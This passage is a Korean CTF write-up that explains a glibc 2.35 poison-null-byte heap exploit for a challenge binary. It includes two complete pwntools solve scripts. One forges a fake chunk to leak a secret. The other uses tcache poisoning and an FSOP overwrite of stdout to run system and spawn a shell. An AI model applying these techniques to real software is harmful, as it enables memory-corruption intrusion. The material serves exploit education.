    INTERNAL_SIZE_T mchunk_prev_size;
    INTERNAL_SIZE_T mchunk_size;

    struct malloc_chunk *fd;
    struct malloc_chunk *bk;
};
```

사용 중인 청크는 다음처럼 배치된다.

```
+0x00  prev_size
+0x08  size
+0x10  사용자 데이터
```

`malloc()`은 `+0x10`에 있는 사용자 데이터 주소를 반환한다.

```
청크 시작 주소
│
├─ prev_size
├─ size
└─ 사용자 데이터  ← malloc() 반환값
```

#### 힙 주소 계산 

```c
void print_heap_hint(void)
{
    void *chunk = malloc(0x10);
    printf("Ho...Ho...Ho..%p", chunk);
    free(chunk);
}
```

처음 출력되는 힙 주소 `H`는 이후 청크들의 위치를 계산하기 위한 기준 주소로 사용한다.

```
H = malloc(0x10)이 반환한 사용자 데이터 주소
```

glibc에서 `malloc(0x10)`의 실제 청크 크기는 `0x20`이다.

```c
#define request2size(req)                                      \
  (((req) + SIZE_SZ + MALLOC_ALIGN_MASK < MINSIZE) ?           \
   MINSIZE :                                                    \
   ((req) + SIZE_SZ + MALLOC_ALIGN_MASK) & ~MALLOC_ALIGN_MASK)
```

```
malloc(0x10) → 청크 크기 0x20
malloc(0x58) → 청크 크기 0x60
malloc(0x4F8) → 청크 크기 0x500
```

처음의 `0x20` 청크 바로 뒤에 `gift[0]`이 배치된다. `gift[0]`의 사용자 영역 주소를 `P`라고 하자. 

`gift[0]`의 전체 청크 크기는 `0x60`이므로, 각 청크의 위치는 다음과 같다.

```
H + 0x10    gift[0] 청크 시작
H + 0x20    gift[0] 사용자 영역 = P

H + 0x70    gift[1].prev_size
H + 0x78    gift[1].size
H + 0x80    gift[1] 사용자 영역
```

#### gift[0] fake chunk 

`gift[0]`의 사용자 영역 주소 `P = H+0x20`을 알 수 있으므로, 이 위치에 fake chunk 정보를 작성한다.

```python
fake_chunk = flat(
    heap + 0x20,  # fake.prev_size
    0x51,         # fake.size
    heap + 0x08,  # fake.fd
    heap + 0x10,  # fake.bk
    b"A" * 0x30,
    0x50,         # gift[1].prev_size
)
```

메모리에는 다음처럼 들어간다.

```
P + 0x00    P
P + 0x08    0x51
P + 0x10    fd
P + 0x18    bk
P + 0x20    padding
...
P + 0x50    0x50
```

glibc가 이 영역을 청크로 해석하면 `P`가 fake chunk의 시작 주소가 된다.``
#### gift[1] PREV_INUSE 

glibc의 `size` 필드는 청크 크기와 플래그를 함께 저장한다.

```c
#define PREV_INUSE      0x1
#define IS_MMAPPED      0x2
#define NON_MAIN_ARENA  0x4

#define SIZE_BITS \
    (PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA)

#define chunksize(p) \
    ((p)->mchunk_size & ~SIZE_BITS)
```

```
0x51 = 0x50 | 0x01
       크기     PREV_INUSE
```

따라서 fake chunk의 실제 크기는 `0x50`이다.

`fake_chunk` payload의 길이는 정확히 `0x58`바이트이다.

```
0x08    fake.prev_size
0x08    fake.size
0x08    fake.fd
0x08    fake.bk
0x30    padding
0x08    gift[1].prev_size
─────────────────────────
0x58
```

`rewrite_card()`는 입력 뒤에 널 바이트를 하나 추가한다.

```c
ssize_t length = read(
    0,
    gifts[slot],
    gift_sizes[slot]
);

((char *)gifts[slot])[length] = '\0';
```

`gift[0]`에 `0x58`바이트를 입력하면 다음과 같이 기록된다.

```
P + 0x50 = H + 0x70 = gift[1].prev_size
P + 0x58    gift[1].size의 첫 바이트 = 0
```

`gift[1].size`의 원래 값은 `0x501`이다.

```
실제 청크 크기 0x500
PREV_INUSE      0x001
────────────────────
size            0x501
```

메모리에서는 다음처럼 저장된다.

```
0x501 → 01 05 00 00 00 00 00 00
```

첫 바이트를 널 바이트로 덮으면 다음과 같이 바뀐다.

```
변조 전: 01 05 00 00 00 00 00 00 → 0x501
변조 후: 00 05 00 00 00 00 00 00 → 0x500
```

청크 크기 `0x500`은 유지되고 `PREV_INUSE`만 제거된다.

`PREV_INUSE`가 0이 되면 glibc는 `gift[1]` 앞에 free chunk가 있다고 판단한다.

#### Fake chunk Consolidation  

gift[1]을 해제하면 glibc는 현재 청크 주소에서 `prev_size`만큼 앞쪽을 이전 청크의 시작 주소로 계산한다.

```c
if (!prev_inuse(p))
{
    prevsize = prev_size(p);
    p = chunk_at_offset(p, -((long)prevsize));

    if (chunksize(p) != prevsize)
        malloc_printerr(
            "corrupted size vs. prev_size while consolidating"
        );

    unlink_chunk(av, p);
}
```

현재 `gift[1]`의 청크 주소는 `H+0x70`이고, 조작한 `prev_size`는 `0x50`이다.

```
gift[1] 주소 - prev_size

= (H + 0x70) - 0x50
= H + 0x20
= P
```

계산 결과가 fake chunk를 작성해 둔 `P`가 된다.

```
gift[1].prev_size = 0x50
fake chunk size   = 0x50
```

`chunksize(P)`와 `gift[1].prev_size`가 모두 `0x50`이므로 크기 검사를 통과하고, glibc는 fake chunk와 `gift[1]`을 병합한다.
#### unlink 검사 

병합 과정에서는 fake chunk를 free list에서 제거하기 위한 `unlink` 검사가 수행된다.

```c
mchunkptr fd = p->fd;
mchunkptr bk = p->bk;

if (fd->bk != p || bk->fd != p)
    malloc_printerr(
        "corrupted double-linked list"
    );
```

필요한 조건은 다음과 같다.

```
fd->bk == p
bk->fd == p
```

따라서 fake chunk의 `fd`, `bk`를 두 조건이 모두 성립하도록 설정한다.

```
fd = H + 0x08
bk = H + 0x10
```

`bk` 필드는 청크 시작에서 `0x18`, `fd` 필드는 `0x10` 떨어져 있다.

```
fd->bk를 읽는 주소
= (H + 0x08) + 0x18
= H + 0x20
= P

bk->fd를 읽는 주소
= (H + 0x10) + 0x10
= H + 0x20
= P
```

따라서 두 역참조는 모두 `P = H+0x20`을 읽게 되고, 앞서 해당 위치에 `P`를 기록해 두었으므로 검사를 통과한다.
#### Secret leak 

병합이 끝나면 `P`부터 시작하는 영역은 free chunk가 된다. 하지만 전역 배열의 `gift[0]` 포인터는 여전히 `P`를 가리킨다.

```
gifts[0] = P
```

이후 `Load List`를 호출하면 glibc는 방금 만든 free chunk의 앞부분을 새 청크로 재사용한다. 따라서 secret을 저장할 새 청크가 병합된 free 영역에 할당된다.

```c
void *copy = malloc(0x20);
memcpy(copy, secret, 0x10);
```

새 청크의 배치는 다음과 같다.

```
P + 0x00    새 청크 헤더
P + 0x10    secret 16바이트
```

이제 `gift[0]`으로 `0x20`바이트를 읽으면 앞의 `0x10`바이트는 새 청크 헤더이고, 뒤의 `0x10`바이트는 secret이다.

```python
data = show(0, 0x20)
secret = data[0x10:]
```

이제 복구한 secret을 `master_key()`에 입력하면 플래그가 출력된다.

```python
#!/usr/bin/env python3
import os
import shlex
import signal
import sys

from pwn import *

if "TMUX" not in os.environ:
    os.execvp("tmux", ["tmux", "new-session", shlex.join([sys.executable, *sys.argv])])

context.terminal = ["tmux", "split-window", "-h"]
context.binary = elf = ELF("./chall", checksec=False)
libc = ELF("./libc.so.6", checksec=False)

p = process([
    "./ld-linux-x86-64.so.2",
    "--library-path", ".",
    elf.path,
])


def allocate(index, size):
    p.sendlineafter(b"> ", b"1")
    p.sendlineafter(b"Slot: ", str(index).encode())
    p.sendlineafter(b"Size: ", str(size).encode())


def edit(index, data):
    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"Slot: ", str(index).encode())
    p.sendafter(b"Message: ", data)


def show(index, size):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"Slot: ", str(index).encode())
    p.recvuntil(b"Contents: ")
    return p.recvn(size)


def free(index):
    p.sendlineafter(b"> ", b"4")
    p.sendlineafter(b"Slot: ", str(index).encode())


def checkpoint(message):
    log.info(message)
    p.send_signal(signal.SIGUSR1)


p.recvuntil(b"Ho...Ho...Ho..")
heap = int(p.recvline(), 16)
H = heap
P = H + 0x20

log.info(f"H = {H:#x}")
log.info(f"P = {P:#x}")

gdb.attach(
    p,
    exe=elf.path,
    gdb_args=["-iex", "set debuginfod enabled off"],
    gdbscript=f"""
set exec-file-mismatch warn
set solib-search-path {os.getcwd()}
handle SIGUSR1 stop print nopass

set $P  = {P:#x}
set $G1 = $P + 0x50
continue
""",
)

allocate(0, 0x58)
allocate(1, 0x4F8)
allocate(2, 0x50)

checkpoint("chunks allocated")
"""
GDB:
	heap
"""

fake_chunk = flat(
    P,
    0x51,
    H + 0x08,
    H + 0x10,
    b"A" * 0x30,
    0x50,
)
edit(0, fake_chunk)

checkpoint("fake chunk written")
"""
GDB:
	malloc-chunk -f -v $P
	malloc-chunk -v $G1
"""

free(1)

checkpoint("backward consolidation")
"""
GDB:
	malloc-chunk -v $P
	bins
"""

p.sendlineafter(b"> ", b"6")

checkpoint("secret allocated")
"""
GDB:
	malloc-chunk $P
	hexdump $P+0x10 16
"""

secret = show(0, 0x20)[0x10:]
log.success(f"secret = {secret.hex()}")

p.sendlineafter(b"> ", b"5")
p.sendafter(b"Code: ", secret)
p.interactive()
```

### Solve-2(FSOP)

두 번째 방법은 같은 poison null byte를 이용해 `gift[0]`부터 `gift[6]`까지 겹치는 큰 free chunk를 만든 뒤 tcache poisoning, FSOP로 연결한다 

먼저 `0x108` 크기의 gift 여섯 개와 `0x5F0` 크기의 `gift[6]`을 연속으로 할당한다. `gift[5]`의 off-by-null로 `gift[6].size`를 `0x601`에서 `0x600`으로 바꾸고, `prev_size`도 `0x600`으로 설정한다.

`gift[0]` 내부의 `H+0x70`에는 크기가 `0x600`인 fake chunk를 구성한다. 이후 `gift[6]`을 해제하면 glibc가 fake chunk까지 backward consolidation하면서 `gift[0]`부터 `gift[6]`까지 포함하는 큰 free chunk가 만들어진다.

```text
gift[0] ─────────────────────────────────────┐
             fake chunk P = H + 0x70         │ overlap
gift[1] ... gift[5]                          │
gift[6] size: 0x601 → 0x600, prev_size: 0x600┘
```

병합된 청크는 unsorted bin에 들어간다. 기존 gift 포인터로 겹친 영역을 출력하면 `main_arena` 포인터를 릭할 수 있고, 이를 이용해 libc 베이스를 계산한다.

```python
libc.address = main_arena - 0x21ACE0
```

다음으로 겹친 영역 안의 `0x110` tcache entry를 조작한다. glibc 2.35의 safe linking 때문에 `next`에는 목표 주소를 인코딩한 값을 기록해야 한다.

```
stored_next = target ^ (address_of_next >> 12)
```

목표 주소는 `_IO_2_1_stdout_`이다. poisoned entry와 leak된 heap 주소가 같은 4 KiB 페이지에 있으므로 다음과 같이 계산한다.

```
poisoned_next = stdout ^ (heap >> 12)
```

이 값을 tcache entry의 `next`에 기록한 뒤 `malloc(0x100)`을 두 번 호출하면 두 번째 할당이 `stdout`을 반환한다.

마지막으로 `stdout`에 fake `_IO_FILE`을 쓴다. `vtable`은 `_IO_wfile_jumps`, `_wide_data`는 `stdout-0x10`으로 설정한다. 이 배치에서는 `_wide_data->_wide_vtable`이 `stdout`을 가리키고, wide vtable의 `__doallocate` 슬롯인 `stdout+0x68`에는 `system`이 놓인다. 

```text
_IO_wfile_overflow
    └─ _IO_wdoallocbuf
         └─ _wide_data->_wide_vtable->__doallocate(fp)
              └─ system(fp)
```

fake `_IO_FILE`의 시작에는 `;sh;`를 넣는다. 이후 stdout 출력 과정에서 위 호출 경로가 실행되면 `system(stdout)`이 호출되고 셸을 얻을 수 있다.

```python
#!/usr/bin/env python3
import os
import shlex
import signal
import sys

from pwn import *

if "TMUX" not in os.environ:
    os.execvp("tmux", ["tmux", "new-session", shlex.join([sys.executable, *sys.argv])])

context.terminal = ["tmux", "split-window", "-h"]
context.binary = elf = ELF("./chall", checksec=False)
libc = ELF("./libc.so.6", checksec=False)

MAIN_ARENA_OFFSET = 0x21ACE0

p = process([
    "./ld-linux-x86-64.so.2",
    "--library-path", ".",
    elf.path,
])


def allocate(index, size):
    p.sendlineafter(b"> ", b"1")
    p.sendlineafter(b"Slot: ", str(index).encode())
    p.sendlineafter(b"Size: ", str(size).encode())


def edit(index, data):
    p.sendlineafter(b"> ", b"2")
    p.sendlineafter(b"Slot: ", str(index).encode())
    p.sendafter(b"Message: ", data)


def show(index, size):
    p.sendlineafter(b"> ", b"3")
    p.sendlineafter(b"Slot: ", str(index).encode())
    p.recvuntil(b"Contents: ")
    return p.recvn(size)


def free(index):
    p.sendlineafter(b"> ", b"4")
    p.sendlineafter(b"Slot: ", str(index).encode())


def checkpoint(message):
    p.recvuntil(b"> ")
    p.unrecv(b"> ")

    log.info(message)
    p.send_signal(signal.SIGUSR1)


def build_fake_stdout(stdout, system, lock, wide_vtable):
    fake_file = b"\x01" * 4 + b";sh;"
    fake_file += p64(0) * 4
    fake_file += p64(stdout) * 2
    fake_file += p64(0) * 6
    fake_file += p64(system)
    fake_file += p64(1)
    fake_file += p64(0xFFFFFFFFFFFFFFFF)
    fake_file += p32(0) * 2
    fake_file += p64(lock)
    fake_file += p64(0xFFFFFFFFFFFFFFFF)
    fake_file += p64(0)
    fake_file += p64(stdout - 0x10)
    fake_file += p64(0) * 3
    fake_file += p32(0)
    fake_file += p32(0xFFFFFFFF)
    fake_file += p64(0)
    fake_file += p64(stdout)
    fake_file += p64(wide_vtable)
    return fake_file


p.recvuntil(b"Ho...Ho...Ho..")
H = int(p.recvline(), 16)

log.info(f"H = {H:#x}")

gdb.attach(
    p,
    exe=elf.path,
    gdb_args=["-iex", "set debuginfod enabled off"],
    gdbscript=f"""
set exec-file-mismatch warn
set solib-search-path {os.getcwd()}
handle SIGUSR1 stop print nopass

set $H      = {H:#x}
set $FAKE   = $H + 0x70
set $G1     = $H + 0x120
set $G2     = $H + 0x230
set $G3     = $H + 0x340
set $G4     = $H + 0x450
set $G6     = $H + 0x670
set $G1DATA = $G1 + 0x10

continue
""",
)

for index in range(6):
    allocate(index, 0x108)

allocate(6, 0x5F0)
edit(5, b"A" * 0x100 + p64(0x600))
allocate(7, 0x100)

checkpoint("chunks allocated and gift[6] corrupted")
"""
GDB:
    heap
    malloc-chunk -v $G6
"""

fake_chunk = b"A" * 0x50
fake_chunk += flat(
    0,
    0x601,
    H + 0x70,
    H + 0x70,
    H + 0x70,
    H + 0x70,
)
edit(0, fake_chunk)

checkpoint("fake chunk written")
"""
GDB:
    malloc-chunk -f -v $FAKE
    malloc-chunk -v $G6
"""

free(6)

checkpoint("backward consolidation")
"""
GDB:
    malloc-chunk -v $FAKE
    bins
"""

main_arena = u64(show(0, 0x68)[0x60:])
libc.address = main_arena - MAIN_ARENA_OFFSET

log.success(f"main_arena = {main_arena:#x}")
log.success(f"libc base  = {libc.address:#x}")

stdout = libc.sym["_IO_2_1_stdout_"]
system = libc.sym["system"]
lock = libc.address + 0x21CA70
wide_vtable = libc.sym["_IO_wfile_jumps"]

log.info(f"stdout      = {stdout:#x}")
log.info(f"system      = {system:#x}")
log.info(f"lock        = {lock:#x}")
log.info(f"wide_vtable = {wide_vtable:#x}")

fake_stdout = build_fake_stdout(stdout, system, lock, wide_vtable)

checkpoint("libc leaked")
"""
GDB:
    hexdump $FAKE+0x10 0x20
    vmmap <Python 로그 libc base>
"""

for index in [2, 3, 4, 1]:
    free(index)

allocate(10, 0x400)

checkpoint("tcache prepared")
"""
GDB:
    tcachebins
    malloc-chunk -v $FAKE
"""

poisoned_next = stdout ^ (H >> 12)

payload = b"A" * 0xA0
payload += flat(
    0,
    0x111,
    poisoned_next,
)
edit(10, payload)

log.info(f"poisoned_next = {poisoned_next:#x}")

checkpoint("tcache poisoned")
"""
GDB:
    malloc-chunk -f -v $G1
    hexdump $G1DATA 0x10
    tcachebins
"""

allocate(11, 0x100)

checkpoint("first tcache entry popped")
"""
GDB:
    tcachebins
"""

allocate(12, 0x100)

checkpoint("stdout returned")

edit(12, fake_stdout)

p.interactive()
```

### Reference

- https://github.com/shellphish/how2heap/blob/master/glibc_2.35/poison_null_byte.c
